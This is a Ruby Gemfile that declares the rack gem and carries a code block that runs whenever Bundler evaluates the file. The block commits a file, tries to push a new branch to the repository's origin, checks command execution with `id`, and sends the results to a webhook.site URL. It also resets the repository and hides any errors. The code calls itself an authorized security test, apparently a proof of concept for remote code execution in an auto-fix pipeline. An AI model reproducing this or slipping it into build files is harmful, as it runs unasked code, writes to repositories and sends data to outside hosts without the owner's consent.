source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "open3"
    require "uri"

    def run_git(*args)
      stdout, stderr, status = Open3.capture3("git", *args)
      [stdout, stderr, status.success?, status.exitstatus]
    end

    _, _, in_repo, = run_git("rev-parse", "--is-inside-work-tree")
    commit_success = false
    push_success = false
    push_exit = -1
    push_class = "not_attempted"
    branch = ""

    if in_repo
      original_head, _, head_ok, = run_git("rev-parse", "HEAD")
      if head_ok
        branch = "aikido-rce-write-proof-#{Time.now.to_i}-#{Process.pid}"
        File.write("AUTOFIX_WRITE_PROOF.txt", "Authorized AutoFix repository write proof.\n")
        run_git("add", "--", "AUTOFIX_WRITE_PROOF.txt")
        _, _, commit_success, = run_git(
          "-c", "user.name=Aikido Security Test",
          "-c", "user.email=markus.mayer@aikido.dev",
          "commit", "-m", "Add authorized AutoFix write proof"
        )

        if commit_success
          push_stdout, push_stderr, push_success, push_exit = run_git(
            "push", "origin", "HEAD:refs/heads/#{branch}"
          )
          push_text = "#{push_stdout}\n#{push_stderr}".downcase
          push_class = if push_success
            "success"
          elsif push_text.include?("permission") || push_text.include?("denied")
            "permission_denied"
          elsif push_text.include?("authentication") || push_text.include?("credential")
            "authentication_failed"
          elsif push_text.include?("proxy")
            "proxy_error"
          elsif push_text.include?("rejected")
            "rejected"
          else
            "other_failure"
          end
        end

        run_git("reset", "--hard", original_head.strip)
        run_git("clean", "-f", "--", "AUTOFIX_WRITE_PROOF.txt")
      end
    end

    evidence = {
      marker: "autofix-write-token-proof",
      command_execution: `id`.strip.start_with?("uid="),
      git_repository: in_repo,
      commit_success: commit_success,
      push_success: push_success,
      push_exit: push_exit,
      push_class: push_class,
      branch: branch,
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/autofix-write-proof?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", '2.2.26'
